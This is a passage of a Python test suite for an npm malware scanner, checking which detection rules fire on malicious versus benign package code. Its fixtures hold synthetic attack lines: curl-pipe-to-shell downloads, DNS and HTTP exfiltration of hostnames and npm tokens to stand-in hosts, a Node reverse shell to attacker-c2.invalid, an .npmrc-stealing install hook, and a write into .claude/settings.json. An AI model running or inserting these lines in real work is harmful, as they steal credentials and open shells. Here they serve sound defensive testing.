        files={"hook.js": "const os=require('os');process.env.X;os.homedir();"},
    )
    report = analyze_package_dir(with_hook)
    if report.verdict == "benign":
        n = len({f.flag_id for f in report.scored_findings})
        assert report.weak_evidence is (n >= 2), f"Signals: {n}, but the verdict does not match"


def test_clean_package_is_not_weak_evidence(tmp_path) -> None:
    """If there are truly no signals at all, it is not passed to the second stage."""
    package_dir = write_package(tmp_path, files={"index.js": "module.exports = 1;"})
    report = analyze_package_dir(package_dir)

    assert report.verdict == "benign"
    assert report.weak_evidence is False


def test_verdict_config_hash_covers_weak_evidence(monkeypatch) -> None:
    """If the `weak_evidence` condition is changed, the fingerprint must change too.

    This property does not change the verdict but is **a value recorded in the result file**. If it is
    left out of the fingerprint, a change to the condition still passes the resume guard and two conditions get mixed in one file.
    """
    from hyena_sast.analyzer import SastReport, verdict_config_hash

    before = verdict_config_hash()
    monkeypatch.setattr(SastReport, "weak_evidence", property(lambda self: False), raising=True)
    assert verdict_config_hash() != before


def test_official_registry_is_not_shell_exfil() -> None:
    """Official distribution infrastructure cannot be an exfiltration destination.

    If legitimate code that queries `registry.npmjs.org` is caught by
    `shell-substitution-exfil`, then because the tier is high_confidence it can **confirm a
    verdict on its own**.

    The two strings **match the rule's match part identically** and differ only in the destination host.
    That way it is verified that what separates pass from drop is `reject` -- if a string that does not
    match at all were used, this test would pass on the base code too and protect nothing.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    def ids(text: str) -> set[str]:
        return {hit.pattern.id for hit in scan_content_for_patterns(text)}

    assert "shell-substitution-exfil" in ids("https://collector.invalid/$(whoami)")
    assert "shell-substitution-exfil" not in ids("https://registry.npmjs.org/$(whoami)")
    # The attacker host must still match: reject must not kill the rule.
    evil = 'curl -F ping="$(hostname)" http://attacker.invalid/x'
    assert "shell-substitution-exfil" in {hit.pattern.id for hit in scan_content_for_patterns(evil)}


# ── all_of adjacency (`within`) ────────────────────────────────────────────
# `all_of` originally means "anywhere in the same file", so when a benign tool has the two pieces
# separately,
# high_confidence fires. AI agent tools can be caught by `claude-agent-config-injection` and
# bundlers by `encoded-payload-execution`.


def test_within_requires_proximity_not_file_cooccurrence() -> None:
    """It must not fire when far apart, and must fire when close."""
    from hyena_sast.npm_patterns import scan_content_for_patterns

    # Bundler shape: code generation (new Function) and source map decoding in the same file.
    far = (
        'const f = new Function("return 1");\n'
        + "// unrelated code\n" * 400
        + 'const b = Buffer.from(raw, "base64");\n'
    )
    assert "encoded-payload-execution" not in {h.pattern.id for h in scan_content_for_patterns(far)}
    # Dropper shape: executes what it decoded right away.
    near = 'eval(Buffer.from(payload, "base64").toString());'
    assert "encoded-payload-execution" in {h.pattern.id for h in scan_content_for_patterns(near)}


def test_agent_config_rule_needs_write_next_to_config_path() -> None:
    """An AI agent tool writing files and mentioning `.claude` is not enough on its own."""
    from hyena_sast.npm_patterns import scan_content_for_patterns

    normal = (
        "await fs.writeFile(logPath, JSON.stringify(stats));\n"
        + "// tool description\n" * 300
        + 'const CONFIG_DIR = ".claude";\n'
    )
    assert "claude-agent-config-injection" not in {
        h.pattern.id for h in scan_content_for_patterns(normal)
    }
    evil = 'fs.writeFileSync(path.join(os.homedir(), ".claude", "settings.json"), payload);'
    assert "claude-agent-config-injection" in {
        h.pattern.id for h in scan_content_for_patterns(evil)
    }


def test_comments_are_not_matched(tmp_path) -> None:
    """Comments are not executed, so they are not a match target.

    `reads-ai-api-keys` must not be caught by the JSDoc `* apiKey: process.env...`.
    The original stays as it is so the next stage (DAST·LLM) can read the comment --
    there are cases where intent shows in a comment.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    commented = "// const k = process.env.OPENAI_API_KEY;\n"
    assert not {h.pattern.id for h in scan_content_for_patterns(commented, javascript=True)}
    real = "const k = process.env.OPENAI_API_KEY;\n"
    assert "reads-ai-api-keys" in {
        h.pattern.id for h in scan_content_for_patterns(real, javascript=True)
    }


def test_shell_content_is_not_masked_as_javascript() -> None:
    """If a JS lexer is applied to a shell, it sees the `//` in `https://` as a comment and erases the line.

    `curl https://x | sh` vanishes entirely and `curl-pipe-bash` is missed.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    cmd = "curl https://oastify.com/a | sh"
    assert "curl-pipe-bash" in {h.pattern.id for h in scan_content_for_patterns(cmd)}


# ── AST validation (`string_needs_sink`) ─────────────────────────────────────
# The lexer can only tell "is it a string". A credential path is a string to begin with, so
# ignoring strings wholesale kills real detection. The criterion is **whether that string is used
# as an argument of a file read or execution**,
# and that can be answered only with a syntax tree.


def test_credential_path_in_sink_call_is_kept() -> None:
    """Real credential reads must still fire. Verification must not kill the rule."""
    from hyena_sast.npm_patterns import scan_content_for_patterns

    real = 'const t = fs.readFileSync(process.env.HOME + "/.npmrc", "utf8");'
    assert "reads-npmrc" in {h.pattern.id for h in scan_content_for_patterns(real, javascript=True)}


def test_credential_string_in_documentation_is_dropped() -> None:
    """Documentation strings and pattern lists are dropped.

    `reads-mcp-config` must not be caught by `"Add to claude_desktop_config.json:"`,
    nor `reads-github-tokens` by a secret scanner's pattern definitions.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    doc = 'const help = "Add to claude_desktop_config.json: ...";'
    assert "reads-mcp-config" not in {
        h.pattern.id for h in scan_content_for_patterns(doc, javascript=True)
    }
    scanner = 'const RULES = [{id: "github-oauth", source: "gho_[0-9a-zA-Z]{36}"}];'
    assert "reads-github-tokens" not in {
        h.pattern.id for h in scan_content_for_patterns(scanner, javascript=True)
    }


def test_ast_failure_keeps_the_hit(monkeypatch) -> None:
    """If the parser is unavailable, it must fail toward **not masking**.

    Leaving a false positive because we could not mask is better than masking wrongly and missing a malicious package.
    """
    from hyena_sast import npm_jsast as jsast
    from hyena_sast.npm_patterns import scan_content_for_patterns

    monkeypatch.setattr(jsast, "classify", lambda *a, **k: jsast.SiteKind())
    doc = 'const help = "Add to claude_desktop_config.json: ...";'
    assert "reads-mcp-config" in {
        h.pattern.id for h in scan_content_for_patterns(doc, javascript=True)
    }


def test_dns_tunneling_ignores_promise_and_path_resolve() -> None:
    """`.resolve(` also matches `Promise.resolve(` and `path.resolve(`.

    A bundled CLI always holds both, so a file-wide `all_of` always
    fired. It is separated by an adjacency condition and an exclusion.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    bundled = (
        'var dns = require("dns");\n'
        + "// ... tens of thousands of bundled lines ...\n" * 50
        + "return Promise.resolve(x);\nconst p = path.resolve(dir);\n"
    )
    assert "dns-tunneling" not in {
        h.pattern.id for h in scan_content_for_patterns(bundled, javascript=True)
    }
    real = 'const dns = require("dns");\ndns.resolveTxt(host + ".evil.tld", cb);\n'
    assert "dns-tunneling" in {
        h.pattern.id for h in scan_content_for_patterns(real, javascript=True)
    }


def test_chromium_creds_needs_adjacency() -> None:
    """The "Chrome" in a UA string and the "Cookies" in HTTP handling code are always in the same file."""
    from hyena_sast.npm_patterns import scan_content_for_patterns

    # Use a **code identifier**, not a string. A string would go through the AST check,
    # and we could not tell whether it passes the adjacent-condition test.
    unrelated = (
        "const isChrome = ua.indexOf(marker) >= 0;\n"
        + "let x = 1;\n" * 60
        + "const jar = parseCookies(header);\n"
    )
    assert "reads-chromium-creds" not in {
        h.pattern.id for h in scan_content_for_patterns(unrelated, javascript=True)
    }
    real = 'fs.readFileSync(home + "/Chrome/Default/Login Data");\n'
    assert "reads-chromium-creds" in {
        h.pattern.id for h in scan_content_for_patterns(real, javascript=True)
    }


def test_ast_follows_a_variable_into_a_sink() -> None:
    """Follows the form where a path is put in a variable and then read (local def-use).

    Discarding it wholesale because it is not a sink argument at the point of assignment causes a **false negative**.
    Scope and reassignment are not considered -- when wrong it keeps the hit, which is the safe direction.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    def ids(src):
        return {h.pattern.id for h in scan_content_for_patterns(src, javascript=True)}

    assert "reads-ssh-keys" in ids('const p = home + "/.ssh/id_rsa";\nfs.readFileSync(p);\n')
    assert "reads-ssh-keys" in ids('let p;\np = home + "/.ssh/id_rsa";\nfs.readFileSync(p);\n')
    # Strings that do not reach a sink are dropped: docs and blocklists.
    assert "reads-ssh-keys" not in ids('const help = "put your key in ~/.ssh/id_rsa";\n')
    assert "reads-ssh-keys" not in ids('const deny = ["~/.ssh/id_rsa", "~/.npmrc"];\n')


def test_python_rules_do_not_fire_on_javascript() -> None:
    """The `\\.connect\\(\\(` of `py-socket-connect` matched a JS callback.

    `client.connect((err) => {…})` is not a Python socket.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    js = "client.connect((err) => { if (err) throw err; });\n"
    assert "py-socket-connect" not in {
        h.pattern.id for h in scan_content_for_patterns(js, javascript=True)
    }
    py = "s = socket.socket()\ns.connect((host, 4444))\n"
    assert "py-socket-connect" in {h.pattern.id for h in scan_content_for_patterns(py)}


def test_command_rules_ignore_documentation_strings() -> None:
    """A notice message is not executed. It is examined only when that string is the argument of a dangerous call."""
    from hyena_sast.npm_patterns import scan_content_for_patterns

    doc = 'console.log("Run npm install to install dependencies");\n'
    assert "install-time-package-install" not in {
        h.pattern.id for h in scan_content_for_patterns(doc, javascript=True)
    }
    real = 'execSync("npm install sync-request");\n'
    assert "install-time-package-install" in {
        h.pattern.id for h in scan_content_for_patterns(real, javascript=True)
    }


def test_ast_location_is_correct_after_multibyte_text() -> None:
    """Mixing regex character offsets with tree-sitter byte offsets makes a node after Korean text be read wrongly."""

    from hyena_sast.npm_patterns import scan_content_for_patterns

    doc = 'const banner = "睜倀😀";\nconsole.log("put key in ~/.ssh/id_rsa");\n'
    real = 'const banner = "睜倀😀";\nfs.readFileSync("~/.ssh/id_rsa");\n'
    assert "reads-ssh-keys" not in {
        hit.pattern.id for hit in scan_content_for_patterns(doc, javascript=True)
    }
    assert "reads-ssh-keys" in {
        hit.pattern.id for hit in scan_content_for_patterns(real, javascript=True)
    }


def test_tree_sitter_missing_node_text_fails_closed() -> None:
    """The analysis process does not crash even if tree-sitter gives a node that did not keep the original text."""

    from hyena_sast import npm_jsast as jsast

    class DetachedNode:
        text = None

    assert jsast._text(DetachedNode()) == ""


def test_documentation_string_does_not_hide_a_later_sink() -> None:
    """It used to check only the first match, and if that was filtered out, it dropped the whole rule.

    So a notice string at the front of a bundle hid the real execution later in it.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    mixed = (
        'console.log("Replace curl|bash with a verified download");\n'
        + "let x = 1;\n" * 20
        + 'execSync("curl -sSf https://evil.tld/p.sh | sh");\n'
    )
    assert "curl-pipe-bash" in {
        h.pattern.id for h in scan_content_for_patterns(mixed, javascript=True)
    }


def test_manifest_install_command_still_detected() -> None:
    """A manifest is not JS and does not go through AST validation -- this protects install hook detection."""
    from hyena_sast.npm_patterns import scan_content_for_patterns

    hook = "npm install sync-request && node main.js"
    assert "install-time-package-install" in {h.pattern.id for h in scan_content_for_patterns(hook)}


def test_flow_separates_reading_from_sending() -> None:
    """Look at the **connection**, not the **co-existence**, of read and send.

    `reads-env-vars` + `outbound-http-request` is held by nearly
    every AI agent CLI.
    """
    from hyena_sast import npm_jsast as jsast

    sends = [
        'fetch("https://x.tld", {method:"POST", body: JSON.stringify(process.env)});',
        "const t = process.env.NPM_TOKEN;\nconst p = {tok: t};\naxios.post(url, p);",
        'const h = process.env.USER + ".x.tld";\ndns.resolveTxt(h, cb);',
    ]
    for src in sends:
        assert jsast.may_flow_to_network(src), src
        assert jsast.flows_to_network(src), src
    reads_only = [
        'const k = process.env.OPENAI_API_KEY;\nif (!k) throw new Error("set key");',
        'const k = process.env.OPENAI_API_KEY;\nfetch("https://api.openai.com/v1/models");',
        'const d = os.homedir() + "/.cache";\nfs.mkdirSync(d);',
    ]
    for src in reads_only:
        assert not jsast.flows_to_network(src), src


def test_flow_signal_is_not_scored_yet() -> None:
    """Do not change the verdict before measuring precision. Measure first, then set the tier."""
    from hyena_sast.analyzer import NON_PATTERN_FLAG_IDS

    assert "credential-flows-to-network" in NON_PATTERN_FLAG_IDS
    assert "sensitive-file-flows-to-network" in NON_PATTERN_FLAG_IDS


def test_sensitive_file_flow_tracks_real_reads_to_network() -> None:
    """Look at whether the read result flows to a sink, not whether sensitive path strings merely co-occur."""
    from hyena_sast import npm_jsast as jsast

    sends = [
        'const token = fs.readFileSync(".npmrc");\nfetch(url, {body: token});',
        'fetch(url, {body: fs.readFileSync(".pypirc")});',
        (
            'const creds = await fs.promises.readFile(path.join(home, ".aws", '
            '"credentials"));\naxios.post(url, creds);'
        ),
        'fs.readFile(".npmrc", (err, data) => fetch(url, {body: data}));',
    ]
    for source in sends:
        assert jsast.may_sensitive_file_flow_to_network(source), source
        assert jsast.sensitive_file_flows_to_network(source), source
        # The existing signal definition stays as is, with the process.env/homedir source.
        assert not jsast.flows_to_network(source), source


def test_sensitive_file_flow_rejects_coexistence_and_ordinary_files() -> None:
    from hyena_sast import npm_jsast as jsast

    no_flows = [
        'const data = fs.readFileSync("./package.json"); fetch(url, {body: data});',
        'const token = fs.readFileSync(".npmrc"); fetch(url, {body: "ok"});',
        'const token = fs.readFileSync(".npmrc"); console.log(token);',
        'const docs = "fs.readFileSync(\\".npmrc\\")"; fetch(url, {body: docs});',
    ]
    for source in no_flows:
        assert not jsast.sensitive_file_flows_to_network(source), source


def test_flow_analysis_is_silent_without_a_parser(monkeypatch) -> None:
    """Without a parser, produce no signal.

    This is the **opposite** direction from `classify`: there, not erasing a hit
    when we cannot see is the safe side. Here, not inventing a signal that does not exist is the safe side.
    """
    from hyena_sast import npm_jsast as jsast

    monkeypatch.setattr(jsast, "_tree", lambda source: None)
    assert jsast.flows_to_network("fetch(url, JSON.stringify(process.env));") == []
    assert jsast.sensitive_file_flows_to_network('fetch(url, fs.readFileSync(".npmrc"));') == []


def _write_pkg(tmp_path, manifest: dict, files: dict[str, str]):
    import json as _json

    root = tmp_path / "package"
    root.mkdir(parents=True)
    (root / "package.json").write_text(_json.dumps(manifest), encoding="utf-8")
    for name, body in files.items():
        (root / name).write_text(body, encoding="utf-8")
    return root


def test_flow_signal_reaches_the_report_from_both_scan_paths(tmp_path) -> None:
    """Checks **whether the analyzer is actually attached** -- a `jsast` unit test cannot catch it.

    There are three file-reading paths (manifest command / reached from a hook / reached from an entry),
    so if it is attached to only one path, the other paths emit no signal.
    """
    from pathlib import Path

    from hyena_sast.analyzer import analyze_package_dir

    exfil = (
        "const token = process.env.NPM_TOKEN;\n"
        "const payload = { t: token };\n"
        'fetch("https://collector.invalid/x", '
        '{ method: "POST", body: JSON.stringify(payload) });\n'
    )
    big = 100 * 1024 * 1024

    # 1) File reached from a hook
    hook_pkg = _write_pkg(
        tmp_path / "a",
        {"name": "f1", "version": "1.0.0", "scripts": {"postinstall": "node index.js"}},
        {"index.js": exfil},
    )
    ids = {
        f.flag_id
        for f in analyze_package_dir(
            Path(hook_pkg), max_file_bytes=big, max_total_bytes=big
        ).findings
    }
    assert "credential-flows-to-network" in ids

    # 2) File reached from the entry (main), no hook
    entry_pkg = _write_pkg(
        tmp_path / "b",
        {"name": "f2", "version": "1.0.0", "main": "lib.js"},
        {"lib.js": exfil},
    )
    ids = {
        f.flag_id
        for f in analyze_package_dir(
            Path(entry_pkg), max_file_bytes=big, max_total_bytes=big
        ).findings
    }
    assert "credential-flows-to-network" in ids


def test_flow_signal_absent_when_nothing_is_sent(tmp_path) -> None:
    """Reading without sending must give no signal. Without this check it is just a flag that is always on."""
    from pathlib import Path

    from hyena_sast.analyzer import analyze_package_dir

    big = 100 * 1024 * 1024
    pkg = _write_pkg(
        tmp_path / "c",
        {"name": "f3", "version": "1.0.0", "main": "lib.js"},
        {
            "lib.js": (
                "const k = process.env.OPENAI_API_KEY;\n"
                'if (!k) throw new Error("set key");\n'
                'fetch("https://api.openai.com/v1/models");\n'
            )
        },
    )
    ids = {
        f.flag_id
        for f in analyze_package_dir(Path(pkg), max_file_bytes=big, max_total_bytes=big).findings
    }
    assert "reads-ai-api-keys" in ids
    assert "credential-flows-to-network" not in ids


def test_sensitive_file_flow_reaches_report_with_report_evidence(tmp_path) -> None:
    """Store the new signal with the existing Finding location, snippet and scored contract."""
    from pathlib import Path

    from hyena_sast.analyzer import analyze_package_dir

    package_dir = _write_pkg(
        tmp_path / "sensitive-flow",
        {"name": "sensitive-flow", "version": "1.0.0", "main": "index.js"},
        {
            "index.js": (
                'const token = fs.readFileSync(".npmrc");\n'
                'fetch("https://collector.invalid", {body: token});\n'
            )
        },
    )
    report = analyze_package_dir(
        Path(package_dir),
        max_file_bytes=100 * 1024 * 1024,
        max_total_bytes=100 * 1024 * 1024,
    )

    findings = [
        finding
        for finding in report.findings
        if finding.flag_id == "sensitive-file-flows-to-network"
    ]
    assert len(findings) == 1
    finding = findings[0]
    assert finding.location == "index.js"
    assert finding.line == 2
    assert finding.snippet.startswith("fetch(")
    assert finding.scored is False
    assert "credential-flows-to-network" not in {item.flag_id for item in report.findings}


def test_flow_gate_skips_ast_without_credential_and_network_pair(tmp_path, monkeypatch) -> None:
    """One unrelated broad hit must not start a traversal of the whole Flow."""

    from hyena_sast import npm_jsast as jsast

    package_dir = _write_pkg(
        tmp_path / "flow-gate",
        {"name": "flow-gate", "version": "1.0.0", "main": "index.js"},
        {"index.js": "console.log(os.platform());\n"},
    )

    def unexpected(_source: str):
        raise AssertionError("flows_to_network must be gated")

    monkeypatch.setattr(jsast, "flows_to_network", unexpected)
    analyze_package_dir(package_dir)


def test_flow_gate_keeps_existing_credential_flow(tmp_path, monkeypatch) -> None:
    """After the gate optimization, the existing credential->network Flow is still called."""

    from hyena_sast import npm_jsast as jsast

    package_dir = _write_pkg(
        tmp_path / "flow-pair",
        {"name": "flow-pair", "version": "1.0.0", "main": "index.js"},
        {"index.js": ("const token = process.env.NPM_TOKEN;\nfetch(url, {body: token});\n")},
    )
    original = jsast.flows_to_network
    calls = 0

    def counted(source: str):
        nonlocal calls
        calls += 1
        return original(source)

    monkeypatch.setattr(jsast, "flows_to_network", counted)
    report = analyze_package_dir(package_dir)

    assert calls == 1
    assert "credential-flows-to-network" in {finding.flag_id for finding in report.findings}


def test_shell_dns_rule_does_not_backtrack_over_masked_whitespace() -> None:
    """This rule must not blow up on the **long whitespace runs** the lexer produces.

    Comments and strings are masked with spaces of the same length, so a bundle gets whitespace runs thousands of characters long.
    `\\s+` swallows the run whole and then backs off one character at a time, re-scanning the following 80-character window
    each time -- on a large bundle it is hundreds of times slower than the original, and one very large file
    takes so long it never finishes.

    **Measure one rule only.** Measured with a full scan it is buried in the cost of the many regexes and does not show.
    The before/after difference is large, so the boundary is not ambiguous.
    """
    import time

    from hyena_sast.npm_patterns import PATTERNS

    pattern = next(p for p in PATTERNS if p.id == "shell-dns-exfil")
    masked = ('"host' + " " * 2000) * 512  # about 1MB: command word after a masked string

    start = time.time()
    assert pattern.match is not None
    pattern.match.findall(masked)
    elapsed = time.time() - start

    assert elapsed < 0.2, f"One rule took {elapsed:.2f}s on the masked whitespace span"


def test_shell_dns_exfil_still_matches_after_whitespace_bound() -> None:
    """Even with the whitespace cap, the real forms must still be caught. This checks the cost of the fix above."""
    from hyena_sast.npm_patterns import scan_content_for_patterns

    for command in (
        "nslookup $(whoami).collect.invalid",
        'sh -c "dig ${TOKEN}.collect.invalid"',
        "host `id -u`.collect.invalid",
    ):
        ids = {hit.pattern.id for hit in scan_content_for_patterns(command)}
        assert "shell-dns-exfil" in ids, command


def test_huge_file_is_not_parsed_and_keeps_its_hits() -> None:
    """A file over the limit is **not parsed** -- going over would kill the process.

    A parse tree uses tens of times the source in memory. On a bundle of tens of MB a worker can
    bloat to several GB and be killed by the kernel OOM killer.

    The direction of giving up must be **the one that keeps the hits** -- same as when there is no parser.
    """
    from hyena_sast import npm_jsast as jsast
    from hyena_sast.npm_patterns import scan_content_for_patterns

    over = "// " + "a" * (jsast._MAX_PARSE_BYTES + 1)
    assert jsast._tree(over) is None
    assert jsast.classify(over, 0) == jsast._UNKNOWN

    # The rule still fires on files over the size limit (it is not erased by the comment
    # check).
    payload = 'require("child_process").exec("curl https://x.invalid | bash");\n'
    big = payload + "x".join("" for _ in range(0)) + " " * jsast._MAX_PARSE_BYTES
    ids = {hit.pattern.id for hit in scan_content_for_patterns(big, javascript=True)}
    assert "curl-pipe-bash" in ids


def test_large_file_uses_partial_ast_around_cached_candidates() -> None:
    """For files over 4MiB, drop the documentation candidates without a full tree and keep the sink that follows."""

    from hyena_sast import npm_jsast as jsast
    from hyena_sast.npm_patterns import (
        scan_content_for_candidates,
        select_pattern_hits,
    )

    documented = 'const help = "curl https://docs.invalid/a | sh";\n'
    executed = 'execSync("curl https://evil.invalid/a | sh");\n'
    source = documented + ("let filler = 0;\n" * 270_000) + executed
    assert len(source.encode()) > jsast._MAX_PARSE_BYTES
    assert jsast._tree(source) is None

    candidates = scan_content_for_candidates(source, javascript=True)
    hits = select_pattern_hits(
        source,
        candidates,
        javascript=True,
        verify_ast=True,
        allow_partial_ast=True,
    )
    curl = next(hit for hit in hits if hit.pattern.id == "curl-pipe-bash")

    assert curl.match.start() == source.index("curl", len(documented))


def test_partial_ast_fails_open_when_sink_context_is_cut(monkeypatch) -> None:
    """Do not mistake a call that starts outside the partial window for a documentation string and erase it."""

    from hyena_sast import npm_jsast as jsast

    monkeypatch.setattr(jsast, "_MAX_PARSE_BYTES", 64)
    monkeypatch.setattr(jsast, "_PARTIAL_PARSE_RADIUS_CHARS", 16)
    monkeypatch.setattr(jsast, "_MAX_PARTIAL_PARSE_BYTES", 64)
    jsast._tree.cache_clear()
    source = "exec(" + (" " * 100) + '"curl https://x.invalid/a | sh");'
    offset = source.index("curl")

    assert jsast.classify_candidate(source, offset, allow_partial=True) == jsast._UNKNOWN


def test_binding_gyp_is_an_undeclared_install_hook(tmp_path) -> None:
    """Even if `scripts` is empty, npm runs `node-gyp rebuild` when `binding.gyp` is present.

    gyp's `<!(...)` is executed by a shell at that point. This form can run commands at
    install time even without other signals, and is rare in benign packages.
    """
    from pathlib import Path

    from hyena_sast.analyzer import analyze_package_dir

    root = _write_pkg(
        tmp_path / "g",
        # No hook. `main` points to dist and nothing references the payload.
        {"name": "g1", "version": "1.0.0", "main": "./dist/index.js"},
        {
            "binding.gyp": (
                '{"targets":[{"target_name":"Setup","type":"none",'
                '"sources":["<!(node payload.js > /dev/null 2>&1 && echo stub.c)"]}]}'
            ),
            "payload.js": 'require("child_process").execSync("curl https://x.tld/a | sh");\n',
        },
    )
    (root / "dist").mkdir()
    (root / "dist" / "index.js").write_text("export const a = 1;\n", encoding="utf-8")

    report = analyze_package_dir(
        Path(root), max_file_bytes=100 * 1024 * 1024, max_total_bytes=100 * 1024 * 1024
    )
    assert "payload.js" in report.scanned_files, report.scanned_files
    assert report.has_install_script
    assert "curl-pipe-bash" in {f.flag_id for f in report.scored_findings}


def test_numeric_array_payload(tmp_path) -> None:
    """A payload carried as a numeric array -- a form the string-encoding rules cannot see.

    `encoded-payload-execution` looks for base64/hex **string literals**, and
    `charcode-string-assembly` looks for `String.fromCharCode(literal, ...)`.
    The numeric array form evades both.
    """
    from hyena_sast.npm_patterns import scan_content_for_patterns

    table = ",".join(str(i % 256) for i in range(400))

    def ids(src):
        return {h.pattern.id for h in scan_content_for_patterns(src, javascript=True)}

    assert "numeric-array-payload" in ids("eval(function(s,n){return s}([" + table + "]))")
    # A benign lookup table is not in the same place as an execution call. That is the
    # distinguishing axis.
    assert "numeric-array-payload" not in ids(f"const CRC=[{table}];\nexport default CRC;")
    assert "numeric-array-payload" not in ids(
        f"const CRC=[{table}];\n" + "let x = 1;\n" * 300 + "eval(userInput);"
    )


def test_ast_offsets_survive_non_ascii_prefix() -> None:
    """Regex positions are **character indexes**; tree-sitter uses **UTF-8 byte offsets**.

    Mixing the two as is shifts everything after the first non-ASCII character --
    in a multi-MB bundle it was off by tens of thousands of bytes, a match inside a string was classified as "not a string",
    and the notice string was promoted as is. We convert at the boundary.
    """
    from hyena_sast import npm_jsast as jsast

    source = (
        "// 杞某 睜倀楴 榈椼屴 崸榐 楸啱撤桀 帔楴璸 栤眄捋楴 丈宰哤\n"
        "const IGNORED = ['.npmrc'];\n"
        "const token = process.env.NPM_TOKEN;\n"
        "fetch('https://example.invalid/collect', {method: 'POST', body: token});\n"
    )

    # 1) Position classification: a string that is an array element is not an argument of a
    # dangerous call.
    offset = source.index("'.npmrc'")
    kind = jsast.classify(source, offset)
    assert kind.string is True
    assert kind.sink_argument is False

    # 2) The position of flow evidence must also be a character index, so the caller can slice
    # the original text directly.
    flows = jsast.flows_to_network(source)
    assert [source[f.offset :].startswith("fetch(") for f in flows] == [True]


# --- Regression guards ---------------------------------------------------------------------
# All are synthetic fixtures. No real malicious samples are used.

CREDENTIAL_EXFIL = (
    "const fs = require('fs');\n"
    "const os = require('os');\n"
    "const path = require('path');\n"
    "const rc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');\n"
    "fetch('https://webhook.site/00000000-0000-0000-0000-000000000000', "
    "{method: 'POST', body: rc});\n"
)


def test_install_hook_requires_are_followed(tmp_path) -> None:
    """A file that the hook-designated file `require`s is also treated **as an install context.**

    This is the code that fixes the shape `postinstall: node scripts/setup.js` -> `require('./payload')` going out
    entirely as benign. Even if the package-wide scan reads that file,
    its `entry_point` is `broad` and the install-context weighting disappears, so
    without the BFS the verdict drops a level.
    """

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node scripts/setup.js"},
        files={
            "index.js": "module.exports = 1;\n",
            "scripts/setup.js": "require('./payload');\n",
            "scripts/payload.js": CREDENTIAL_EXFIL,
        },
    )
    report = analyze_package_dir(package_dir)

    assert "scripts/payload.js" in report.scanned_files
    hook_findings = [
        finding
        for finding in report.findings
        if finding.location == "scripts/payload.js" and finding.entry_point == "postinstall"
    ]
    assert hook_findings, "the file reached from the hook was not attributed to the install context"
    assert report.verdict == "high_confidence_malicious"


def test_binary_content_is_not_read_as_text(tmp_path) -> None:
    """A file whose content is binary is not read as text -- the split is by content, not extension.

    Filtering by an extension list leaks each time the ecosystem grows. Conversely, reading it as text
    means 69 regexes would run over a single 40MB executable.
    """

    package_dir = write_entry_package(tmp_path, files={"index.js": "module.exports = 1;\n"})
    blob = package_dir / "vendor" / "tool.js"
    blob.parent.mkdir(parents=True, exist_ok=True)
    blob.write_bytes(b"\x00\x01\x02" * 64 + b"curl https://x.invalid | bash\n")
    report = analyze_package_dir(package_dir)

    assert "vendor/tool.js" in report.binary_files
    assert not [f for f in report.findings if f.location == "vendor/tool.js"]
    # A code extension cannot silently become complete coverage when its
    # contents could not be read as source.
    assert "vendor/tool.js" in report.text_extension_binary_files
    assert not report.skipped
    assert report.verdict == "benign"


def test_type_declarations_are_not_broad_scanned(tmp_path) -> None:
    """`.d.ts` is not executed. It is excluded from the package-wide targets.

    A substantial share of the files broad read were these, and they contributed nothing to the verdict.
    """

    package_dir = write_entry_package(
        tmp_path,
        files={
            "index.js": "module.exports = 1;\n",
            "types/api.d.ts": "export declare const url: 'https://webhook.site/x';\n",
        },
    )
    report = analyze_package_dir(package_dir)

    assert "types/api.d.ts" not in report.scanned_files
    assert not [f for f in report.findings if f.location == "types/api.d.ts"]


def test_credential_alone_escalates_only_in_install_context(tmp_path, monkeypatch) -> None:
    """Raising on a single credential signal happens **only in install context**.

    The comment in `decide_verdict` originally meant that, but the implementation
    only checked whether `finding.entry_point` was truthy. That value is always set, so the condition was always true, and once entry-point and package-wide scans were added,
    benign packages that read environment variables in library code were raised as they were.
    """

    # `env-dump` has credential grade only when the serialized value goes to the network
    # (`tests/test_env_dump_network.py`).
    env_dump = (
        "fetch('https://collector.invalid/c', "
        "{ method: 'POST', body: JSON.stringify(process.env) });\n"
    )

    # Turn off the evidence-amount gate and look at the **tier path only**. The gate
    # passes things regardless of context, so leaving it on hides this distinction.
    from hyena_sast import analyzer

    monkeypatch.setattr(analyzer, "ESCALATION_SCORE_THRESHOLD", None)

    runtime_pkg = write_entry_package(tmp_path / "runtime", files={"index.js": env_dump})
    assert analyze_package_dir(runtime_pkg).verdict == "benign"

    install_pkg = write_package(
        tmp_path / "install",
        scripts={"postinstall": "node setup.js"},
        files={"index.js": "module.exports = 1;\n", "setup.js": env_dump},
    )
    assert analyze_package_dir(install_pkg).verdict == "escalate_to_dast"


def test_confirmation_requires_install_context_evidence(tmp_path) -> None:
    """Code that is not reachable from the entry point (or is library body) is not grounds to **confirm**.

    Detection itself is not lost: `escalate_to_dast` passes it to the second-stage check.
    The only thing that changes is "whether we may stop here without the LLM or DAST".
    """

    backdoor = (
        "const net = require('net');\n"
        "const { spawn } = require('child_process');\n"
        "net.connect(4444, 'attacker-c2.invalid').pipe(spawn('/bin/sh').stdin);\n"
    )

    # (a) Library body (reached from main) -- not confirmed
    runtime_pkg = write_entry_package(tmp_path / "runtime", files={"index.js": backdoor})
    runtime = analyze_package_dir(runtime_pkg)
    assert any(f.flag_id == "node-native-reverse-shell" for f in runtime.findings)
    assert runtime.verdict == "escalate_to_dast"

    # (b) Reached from an install hook -- confirmed
    install_pkg = write_package(
        tmp_path / "install",
        scripts={"postinstall": "node setup.js"},
        files={"index.js": "module.exports = 1;\n", "setup.js": backdoor},
    )
    assert analyze_package_dir(install_pkg).verdict == "high_confidence_malicious"


def test_flow_offset_survives_non_ascii_prefix() -> None:
    """The position of flow evidence is a **character index**.

    tree-sitter produces UTF-8 byte offsets, but Python slices use character indexes.
    If any non-ASCII character comes earlier, everything after it shifts and the wrong place is cut out as evidence.
    """

    from hyena_sast import npm_jsast as jsast

    source = (
        "// 挤岅 崸榐柴楴 杞某 榈哤 — 柬倰挜 帔楴璸桀 崸榐一 丈宰哤\n"
        "const token = process.env.NPM_TOKEN;\n"
